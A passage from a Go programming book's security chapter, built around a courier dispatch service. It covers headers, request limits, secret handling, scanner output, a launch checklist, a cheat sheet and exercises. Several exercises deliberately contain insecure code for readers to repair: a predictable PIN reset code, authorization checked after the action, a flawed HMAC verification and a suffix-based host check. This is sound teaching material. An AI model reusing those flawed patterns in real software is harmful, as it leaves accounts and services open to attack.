the first defense, and a header, `Content-Security-Policy`, can be the second.
It tells the browser where scripts may come from. Two more belong on such a
page. `Strict-Transport-Security` makes browsers insist on `https`, and
`X-Content-Type-Options: nosniff` stops them from guessing that a text is a
script.[^headers]

## What a stranger may cost you

A request that costs the sender nothing can be dear to us. We went through the
routes and asked what the most expensive thing is that a stranger can make each
of them do:

| What they send           | What it costs without a limit        | Our limit                                                        | Chapter |
| ------------------------ | ------------------------------------ | ---------------------------------------------------------------- | ------- |
| Headers, very slowly     | A connection for as long as it takes | `ReadHeaderTimeout`                                              | 17      |
| A body that doesn't end  | Memory                               | `MaxBytesReader`, 64 KiB                                         | 17      |
| A small file, compressed | A full disk                          | Count the bytes that come out                                    | 15      |
| Wrong PINs               | 19 MiB and 16 ms of a core each      | Five per courier, four at a time. None yet for invented couriers | 10      |
| An open event stream     | A goroutine and a poll per second    | None yet                                                         | 17      |

The last two rows have gaps we know about. When a limit is reached, say whose it
is: 429 if this caller has asked too often, and 503 if the service is full.

## Keeping our own secrets

Dispatch has two, the database password and the staff token.
[Chapter 19](./command-line-and-config.md) kept them out of flags and logs. In
[chapter 29](./building-shipping-running.md) `docker inspect` shows them to
anybody who may use Docker on the machine.

We accept that, for one reason. Whoever may use Docker can start a container
that has the whole disk of the host in it, as Docker's own documentation points
out.[^docker] Hiding a variable from such a person achieves little. What worries
us more is a program we start that inherits the environment, or a crash reporter
that helpfully attaches it. So new programs read secrets from files. Dispatch
stays as it is until we touch it, on machines that only Ines and Kofi can log in
to.

If a secret does get out, change it. Removing it from the repository in the next
commit removes it from nobody's clone. A log line, a ticket, or a screenshot
counts as "out" as well. Practice the change before you need it, so that nobody
hesitates. For the staff token it takes a restart and a word with Ruben, and a
minute in which some servers want the old one
([chapter 29](./building-shipping-running.md)).

In memory there is not much to be done. A string can't be overwritten, and the
garbage collector may leave a value lying around after you've dropped it. Anyone
who can read the memory of `dispatchd` has the token, so protect core dumps like
the database. For code that handles keys there's an experiment, `runtime/secret`
(Go 1.26, switched on with `GOEXPERIMENT=runtimesecret`), which erases what a
function leaves behind in registers, stack, and new heap memory, on
Linux.[^go126] Our token has to stay in memory for as long as we need it, so it
wouldn't help.

If a customer sends you a form that says _FIPS 140-3_, it's about a standard of
the US government for cryptography. Build with `GOFIPS140` (Go 1.24) to select a
frozen version of Go's cryptographic module, and the program runs in FIPS mode
unless you say otherwise. The Go team warns that using a validated module may
not be enough to satisfy your requirement.[^fips] Argon2id isn't part of it, so
PINs would move to `crypto/pbkdf2` (Go 1.24), as OWASP suggests for this
case.[^passwords] If nobody has sent you the form, leave the mode off.

## What a scanner can see

`gosec` reads source code and looks for patterns that are often a mistake. We
ran v2.31.0 over [the lesson](./code/lessons/security/security_test.go) that
belongs to this chapter, and it found the line that Ines had copied:

```sh
$ go install github.com/securego/gosec/v2/cmd/gosec@v2.31.0
$ gosec -quiet -tests ./security/...   # in code/lessons
...security_test.go:67] - G402 (CWE-295): TLS InsecureSkipVerify set to true.
  (Confidence: HIGH, Severity: HIGH)
...
```

It didn't mind the shell. Then we ran it over `dispatch-flat`, the server that
gives Wim's orders to anybody. It has a single complaint, about cross-site
scripting in a line that writes JSON, and that one is a false alarm. About
`req.CourierID` it says nothing, since it can't know which number ought to come
from a session.

Run it in CI anyway. golangci-lint includes it, so it's one line in the
configuration from [chapter 7](./packages-and-layout.md). Run `govulncheck` too,
which looks for known vulnerabilities in other people's code that you call
([chapter 12](./living-with-dependencies.md)). And give the functions that read
strangers' bytes a fuzz test, as [chapter 22](./fuzzing-benchmarks-synctest.md)
does. Ask it for something that must always hold, such as that no input makes
`Decode` answer with a 500.

None of the three would have found the hole at the start of this chapter. Joost
found it. To find the next one, a person has to take a route and read where each
number in it comes from. Then they write a test in which the wrong courier asks.

## Before strangers get in

This is the list we now go through for every new route. It's short, because a
long one gets ticked without reading.

- Who may call this? Is there a test with no token, and one with somebody
  else's?
- Which values came from the caller, and does any of them say who the caller is?
- What does the answer contain that this caller doesn't need?
- Where does each string end up: SQL, HTML, a shell, a path, a log, a URL?
- What is the most expensive request, and what stops the thousandth?
- If this token, link, or key leaks today, how do we take it back?

For Dispatch, some answers are still "no" and "we don't". It has 320 couriers
who know each other, and it's not ready for strangers. Before it is, it needs:

- a limit for sign-ins, per address and in total, in front of the hash,
- a pepper, or something longer than six digits,
- a way to change a PIN and end all sessions of a lost phone, without SQL,
- a token for each member of staff,
- an end date for tracking links, and a limit on open streams.

## Cheat sheet

| Situation                          | Do this                                                 |
| ---------------------------------- | ------------------------------------------------------- |
| Find out who is calling            | From the session, never from the body                   |
| A request names an object          | Compare its owner with the caller, in the query         |
| It belongs to somebody else        | 404, the same as for one that doesn't exist             |
| Store a password or PIN            | `argon2.IDKey`, with a salt and the settings beside it  |
| Limit guesses                      | Count in one statement, then check                      |
| Make a token                       | `rand.Text()` (Go 1.24)                                 |
| Store a token                      | `sha256.Sum256`, and an expiry date                     |
| Compare secrets                    | `subtle.ConstantTimeCompare`, `hmac.Equal`              |
| Check that a message is genuine    | HMAC over the raw bytes, before decoding                |
| Trust a certificate of your own    | `tls.Config{RootCAs: roots}`                            |
| Show a stranger's text on a page   | `html/template`                                         |
| Run a program on a stranger's file | `exec.Command(name, args...)`, without a shell          |
| Fetch a URL from a stranger        | A list of hosts and no redirects, or a `Control`        |
| A page with a login cookie         | `CrossOriginProtection`, `__Host-`, and no `GET` writes |

## Self-check

1. The old store compared the offer with a courier id, and had a test for it.
   Why could Joost still accept Wim's offer?
2. Why is SHA-256 wrong for a PIN and right for a session token?
3. Somebody moves the call of `Attempt` below `checkPIN`, because it "saves a
   write". All tests with one request at a time pass. What broke?
4. Wim loses his phone at noon. What do you do with our tokens, and what would
   you have to do with JWTs?
5. A client with `InsecureSkipVerify` talks to its server over TLS 1.3 with a
   post-quantum key exchange. What is it still not protected from?
6. The link that a restaurant sends has a host name that resolves to a public
   address when you check it. Why isn't that enough?

## Exercises

Solutions are in [appendix A](./solutions.md).

1. **Easy.** `POST /offers/1/accept` is called without a token, with the staff
   token, by courier 217, by Wim, and by Wim again. Predict the five statuses,
   and then run them.
2. **Easy.** A courier types four wrong PINs, then the right one, then five
   wrong ones, all within ten minutes. Which attempts are checked at all? What
   changes if the right one had come sixth?
3. **Easy.** Marit wants a code that she can text to a courier who forgot his
   PIN. This one is a different number for every courier. Show how a stranger
   gets Wim's, and repair it.

   ```go
   func resetCode(courier int64) string {
   	r := rand.New(rand.NewPCG(uint64(courier), 2027)) // math/rand/v2
   	return fmt.Sprintf("%06d", r.IntN(1_000_000))
   }
   ```

4. **Medium.** A courier may end their own shift, and nobody else's. This
   handler answers 404 to everybody else, and it's still broken. Find out how,
   and repair it. You'll need to change more than the handler.

   ```go
   func (a api) end(
   	w http.ResponseWriter, r *http.Request, caller httpx.Caller,
   ) error {
   	id, err := httpx.PathID(r)
   	if err != nil {
   		return err
   	}
   	shift, err := a.service.End(r.Context(), id)
   	if err != nil {
   		return err
   	}
   	if !caller.MayActFor(shift.Courier.ID) {
   		return httpx.ErrNotFound
   	}
   	return httpx.Respond(w, http.StatusOK, body(shift))
   }
   ```

5. **Medium.** This is what the cash register calls. It refuses genuine
   messages, and it accepts one that somebody has added to. Find both of those,
   and three more things you wouldn't ship.

   ```go
   func ready(key []byte, accept func(order int64) error) http.HandlerFunc {
   	return func(w http.ResponseWriter, r *http.Request) {
   		var event struct {
   			Ready int64 `json:"ready"`
   		}
   		if err := json.UnmarshalRead(r.Body, &event); err != nil {
   			http.Error(w, err.Error(), http.StatusBadRequest)
   			return
   		}
   		body, _ := json.Marshal(event)
   		mac := hmac.New(sha256.New, key)
   		mac.Write(body)
   		if hex.EncodeToString(mac.Sum(nil)) != r.Header.Get("X-Signature") {
   			http.Error(w, "bad signature", http.StatusUnauthorized)
   			return
   		}
   		accept(event.Ready)
   	}
   }
   ```

6. **Medium.** Photos may only come from `https://photos.example`. Write three
   links that this function gets wrong, and repair it.

   ```go
   func ourPhoto(raw string) bool {
   	u, err := url.Parse(raw)
   	return err == nil && strings.HasSuffix(u.Host, "photos.example")
   }
   ```

7. **Hard.** Design a limit for sign-ins per address, behind the proxy. Where
   does the address come from, and who could lie about it? What happens to forty
   couriers on the Wi-Fi of one restaurant? How large can the table of addresses
   get?
8. **Hard.** Add `ChangePIN(ctx, courierID, pin)` to `access`. It has to end all
   of the courier's sessions. Somebody may be signing in with the old PIN at the
   same moment, so say what must happen in one transaction, and test it with two
   couriers.

## Sources

[^bola]:
    OWASP API Security Project,
    [_API1:2023 Broken Object Level Authorization_](https://api-security.owasp.org/editions/2023/en/0xa1-broken-object-level-authorization/), 2023.

[^passwords]:
    OWASP,
    [_Password Storage Cheat Sheet_](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html),
    sections on Argon2id, peppering, and PBKDF2.

[^subtle]:
    The Go Authors,
    [_Package subtle_](https://pkg.go.dev/crypto/subtle@go1.27.5#ConstantTimeCompare),
    Go 1.27.5.

[^nist]:
    NIST,
    [_Digital Identity Guidelines: Authentication and Authenticator Management_](https://pages.nist.gov/800-63-4/sp800-63b.html),
    SP 800-63B-4, 2025, section "Password Verifiers".

[^go124]:
    The Go Authors, [_Go 1.24 Release Notes_](https://go.dev/doc/go1.24), 2025,
    sections "crypto/rand" and "crypto/tls".

[^rand]:
    The Go Authors,
    [_Package rand_](https://pkg.go.dev/crypto/rand@go1.27.5#Text), function
    `Text`, Go 1.27.5.

[^pg]:
    PostgreSQL Global Development Group,
    [_INSERT_](https://www.postgresql.org/docs/18/sql-insert.html), PostgreSQL
    18 documentation, section "ON CONFLICT Clause".

[^authn]:
    OWASP,
    [_Authentication Cheat Sheet_](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html),
    section "Account Lockout".

[^session]:
    OWASP,
    [_Session Management Cheat Sheet_](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html),
    on storing tokens and on renewing the session ID.

[^bearer]:
    Michael B. Jones and Dick Hardt,
    [_The OAuth 2.0 Authorization Framework: Bearer Token Usage_](https://www.rfc-editor.org/rfc/rfc6750.html),
    RFC 6750, IETF, 2012, section 5.3.

[^jwt]:
    Michael B. Jones, John Bradley, and Nat Sakimura,
    [_JSON Web Token (JWT)_](https://www.rfc-editor.org/rfc/rfc7519.html), RFC
    7519, IETF, 2015.

[^jwt-bcp]:
    Yaron Sheffer, Dick Hardt, and Michael B. Jones,
    [_JSON Web Token Best Current Practices_](https://www.rfc-editor.org/rfc/rfc8725.html),
    RFC 8725, IETF, 2020, sections 2.1 and 3.1.

[^jwt-lib]:
    golang-jwt maintainers,
    [_Parser options_](https://github.com/golang-jwt/jwt/blob/v5.4.0/parser_option.go),
    v5.4.0, 2026.

[^http]:
    Roy Fielding, Mark Nottingham, and Julian Reschke,
    [_HTTP Semantics_](https://www.rfc-editor.org/rfc/rfc9110.html#section-15.5.4),
    RFC 9110, IETF, 2022, section 15.5.4.

[^tls]:
    The Go Authors,
    [_Package tls_](https://pkg.go.dev/crypto/tls@go1.27.5#Config), type
    `Config`, Go 1.27.5.

[^hybrid]:
    Douglas Stebila, Scott Fluhrer, and Shay Gueron,
    [_Hybrid Key Exchange in TLS 1.3_](https://datatracker.ietf.org/doc/rfc9954/),
    RFC 9954, IETF, 2026.

[^go126]:
    The Go Authors, [_Go 1.26 Release Notes_](https://go.dev/doc/go1.26), 2026,
    sections "crypto/tls" and "New experimental runtime/secret package".

[^go128]:
    The Go Authors,
    [_Go 1.28 Release Notes (draft)_](https://tip.golang.org/doc/go1.28), read
    on 30 December 2026.

[^template]:
    The Go Authors,
    [_Package html/template_](https://pkg.go.dev/html/template@go1.27.5), Go
    1.27.5.

[^sqli]:
    The Go Authors,
    [_Avoiding SQL injection risk_](https://go.dev/doc/database/sql-injection),
    go.dev.

[^header]:
    The Go Authors,
    [`net/http/header.go`](https://github.com/golang/go/blob/go1.27.5/src/net/http/header.go),
    `headerNewlineToSpace`, and
    [`net/http/internal/http2/write.go`](https://github.com/golang/go/blob/go1.27.5/src/net/http/internal/http2/write.go),
    `encodeHeaders`, Go 1.27.5.

[^headers]:
    OWASP,
    [_HTTP Security Response Headers Cheat Sheet_](https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html),
    `Strict-Transport-Security`, `Content-Security-Policy`, and
    `X-Content-Type-Options`, accessed 2026.

[^imds]:
    Amazon Web Services,
    [_Retrieve security credentials from instance metadata_](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-security-credentials.html)
    and
    [_Access instance metadata for an EC2 instance_](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html),
    Amazon EC2 User Guide.

[^ssrf]:
    OWASP,
    [_Server Side Request Forgery Prevention Cheat Sheet_](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).

[^netip]:
    The Go Authors,
    [_Package netip_](https://pkg.go.dev/net/netip@go1.27.5#Addr.IsPrivate),
    method `Addr.IsPrivate`, Go 1.27.5.

[^webhooks]:
    Standard Webhooks contributors,
    [_Standard Webhooks Specification_](https://github.com/standard-webhooks/standard-webhooks/blob/main/spec/standard-webhooks.md),
    sections on metadata and the signature scheme.

[^cookie]:
    MDN contributors,
    [_Set-Cookie_](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie),
    MDN Web Docs.

[^csrf]:
    OWASP,
    [_Cross-Site Request Forgery Prevention Cheat Sheet_](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html),
    sections on SameSite and on login forms.

[^docker]:
    Docker,
    [_Docker Engine security_](https://docs.docker.com/engine/security/),
    section "Docker daemon attack surface".

[^fips]:
    The Go Authors,
    [_FIPS 140-3 Compliance_](https://go.dev/doc/security/fips140), go.dev.

## Further reading

- OWASP's
  [_API Security Top 10_](https://api-security.owasp.org/editions/2023/en/0x11-t10/).
  Ten short pages with an attack on each. Three of the ten are about
  authorization.
- The cheat sheet on
  [server-side request forgery](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html),
  cited above. Read it before you write a list of forbidden addresses, to see
  how many ways there are to spell one.
- [RFC 8725](https://www.rfc-editor.org/rfc/rfc8725.html), if you have to use
  JWTs. It's a list of things that have gone wrong for others.
- The Go documentation on [FIPS 140-3](https://go.dev/doc/security/fips140),
  once a customer asks.
